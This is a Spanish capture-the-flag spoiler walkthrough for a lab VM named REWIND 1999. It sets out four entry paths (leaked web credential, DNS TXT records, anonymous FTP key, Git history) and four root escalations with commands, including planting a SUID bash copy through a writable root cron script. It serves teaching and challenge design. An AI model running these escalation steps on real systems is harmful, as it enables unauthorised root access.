# REWIND 1999 — SPOILERS 🎞️

> ⚠️ **Si vas a resolver la máquina, deja de leer aquí.** Este archivo explica cómo encontrar las cuatro entradas y las cuatro escaladas. Consultarlo antes de jugar revela el recorrido del reto.
>
> **Player warning:** This page reveals all four entry paths and all four privilege escalation paths. Stop reading if you want to solve the challenge yourself.

La IP depende de la red donde arranque la VM. En los comandos, sustituye `IP_VM` por la IP asignada a REWIND. Las pruebas se hicieron desde Kali contra la VM propia en el laboratorio. Las contraseñas, las claves privadas y los valores de `user.txt` y `root.txt` no se copian en este repositorio: forman parte de las pistas de la máquina o del material privado del creador.

## Primero: cuatro formas de llegar a `user.txt`

Todas terminan en una cuenta limitada del **Ubuntu anfitrión**. Después de entrar, `id` muestra la cuenta utilizada y `cat /home/proyeccion/user.txt` lee la misma bandera. No hace falta completar las cuatro entradas.

### 1. La trastienda — ruta recomendada

La portada de WordPress enlaza un cuaderno de mantenimiento. Su nota pública está en `/wp-content/uploads/1999/notas-trastienda.txt` y contiene una cuenta ficticia de SSH. El camino es seguir el enlace, leer la nota y entrar como `proyeccion` con la contraseña encontrada allí.

```bash
ssh proyeccion@IP_VM
id
cat /home/proyeccion/user.txt
```

El fallo intencionado es publicar una credencial de mantenimiento en la web.

### 2. Las ondas — DNS

La web habla de hacer preguntas de texto a `rewind.test`. El DNS de la VM responde a un registro TXT que señala otro nombre; el segundo TXT contiene la cuenta ficticia `cabina` para SSH.

```bash
dig @IP_VM TXT rewind.test
dig @IP_VM TXT cabina.rewind.test
ssh cabina@IP_VM
id
cat /home/proyeccion/user.txt
```

La contraseña se obtiene de la segunda respuesta, no de una lista de intentos. El fallo es dejar esa información en registros DNS accesibles desde la red del reto.

### 3. El almacén — FTP

El servicio FTP permite leer una caja antigua sin iniciar sesión. `caja_1999.tar.gz` contiene `LEEME.txt` y una clave SSH ficticia llamada `llave_almacen`. La nota explica a qué cuenta corresponde.

```bash
curl ftp://IP_VM/
curl ftp://IP_VM/caja_1999.tar.gz -o caja_1999.tar.gz
tar -tzf caja_1999.tar.gz
tar -xzf caja_1999.tar.gz
cat LEEME.txt
chmod 600 llave_almacen
ssh -i llave_almacen almacen@IP_VM
id
cat /home/proyeccion/user.txt
```

El fallo es dejar una copia con una clave privada del **reto** en un servicio de lectura anónima. La clave es ficticia y solo sirve en este laboratorio.

### 4. La hemeroteca — historial Git

La web enlaza `hemeroteca-1999.bundle`, un archivo de versiones. La versión actual indica que se retiró una clave, pero la rama `respaldo-1999` conserva una configuración antigua con la cuenta ficticia `hemeroteca`. Hay que descargar el paquete desde el enlace web y revisar las ramas.

```bash
git bundle list-heads hemeroteca-1999.bundle
git clone -b respaldo-1999 hemeroteca-1999.bundle hemeroteca
cd hemeroteca
git show HEAD:config/turno.ini
ssh hemeroteca@IP_VM
id
cat /home/proyeccion/user.txt
```

Esta ruta requiere más investigación: borrar una credencial del último archivo no la borra del historial de Git.

## Después: cuatro formas de llegar a `root.txt`

Las cuatro cuentas anteriores pertenecen al grupo `operadores_vhs`. Pueden leer `/opt/rewind/NOTAS_OPERADORES.txt`, que apunta al catálogo, el inventario programado, una herramienta antigua y las copias de recuperación. Se puede combinar **cualquier entrada** con **cualquier escalada**; una sola de cada tipo basta para acabar el reto.

```bash
id
cat /opt/rewind/NOTAS_OPERADORES.txt
```

### 1. Repasar el catálogo — sudo y script modificable

`sudo -l` muestra que el operador puede ejecutar `/opt/rewind/bin/repasar_catalogo.sh` como root. `ls -l` muestra que su grupo puede modificar el archivo. Al ejecutarlo mediante `sudo`, root ejecuta el contenido que haya dejado el operador.

```bash
sudo -l
ls -l /opt/rewind/bin/repasar_catalogo.sh
cp /opt/rewind/bin/repasar_catalogo.sh ~/repasar_catalogo.original
nano /opt/rewind/bin/repasar_catalogo.sh
```

Para comprobar la debilidad en una **copia de prueba**, el script puede contener estas tres líneas:

```bash
#!/bin/bash
id
cat /root/root.txt
```

Después se ejecuta el archivo autorizado y se devuelve su contenido anterior:

```bash
sudo /opt/rewind/bin/repasar_catalogo.sh
cat ~/repasar_catalogo.original > /opt/rewind/bin/repasar_catalogo.sh
```

El resultado muestra `uid=0(root)` del anfitrión y la lectura de `root.txt`. Esta es la escalada recomendada para explicar el mínimo del proyecto.

### 2. Inventario — tarea cron

`/etc/cron.d/rewind-inventario` muestra que root ejecuta cada minuto `/opt/rewind/bin/actualizar_inventario.sh`, aunque el grupo limitado puede editar ese script. En una copia de prueba, una modificación controlada permite crear una shell de prueba con permisos efectivos de root y leer la bandera.

```bash
cat /etc/cron.d/rewind-inventario
ls -l /opt/rewind/bin/actualizar_inventario.sh
cp /opt/rewind/bin/actualizar_inventario.sh ~/actualizar_inventario.original
nano /opt/rewind/bin/actualizar_inventario.sh
```

La prueba documentada dejó estas tres líneas en el script:

```bash
#!/bin/bash
cp /bin/bash /tmp/rewind-root-shell
chmod 4755 /tmp/rewind-root-shell
```

Tras esperar la siguiente ejecución de cron:

```bash
ls -l /tmp/rewind-root-shell
/tmp/rewind-root-shell -p
id
cat /root/root.txt
exit
cat ~/actualizar_inventario.original > /opt/rewind/bin/actualizar_inventario.sh
```

Después de la prueba se retiró también la shell temporal. La debilidad es que una tarea de root utiliza un archivo modificable por otro grupo.

### 3. Rebobinador antiguo — SUID

La herramienta `/opt/rewind/legado/rebobinador` conserva el permiso SUID de root. La `s` aparece al revisar sus permisos. La opción `-p` conserva la identidad **efectiva** de root: `id` puede mostrar el usuario real y `euid=0(root)` a la vez.

```bash
ls -l /opt/rewind/legado/rebobinador
/opt/rewind/legado/rebobinador -p
id
cat /root/root.txt
```

El fallo es mantener una copia antigua de una shell con un permiso privilegiado innecesario.

### 4. Copia de recuperación — cuenta de mantenimiento

La copia `/opt/rewind/backups/recuperacion.conf` es legible para el grupo del reto y contiene una credencial ficticia de `restaurador`. Esa cuenta tiene permisos de sudo. Tras leer la copia se puede cambiar de usuario y comprobar el acceso a root.

```bash
ls -l /opt/rewind/backups/recuperacion.conf
cat /opt/rewind/backups/recuperacion.conf
su - restaurador
sudo -l
sudo id
sudo cat /root/root.txt
```

El fallo es guardar una contraseña reutilizable en una copia que otros usuarios pueden leer.

## Qué se comprobó

Las cuatro entradas llegaron al mismo `user.txt` y las cuatro escaladas permitieron leer el mismo `root.txt` desde la OVA importada en VMware y desde una instancia nueva de TryHackMe. Una segunda instancia de TryHackMe permitió comprobar de nuevo los puertos y la navegación desde Kali. Se restauraron los scripts modificados durante las pruebas; no se ensayaron las dieciséis combinaciones posibles. Los resultados públicos y sus límites están en la [prueba de TryHackMe](prueba-thm.md). Las salidas detalladas y los valores de las banderas permanecen en el dossier **privado** del creador.

> **Aviso para compartir:** el repositorio está privado. Este archivo no debe mostrarse a los jugadores antes de que terminen el reto. Una advertencia escrita no impide que alguien con acceso al repositorio lo lea.

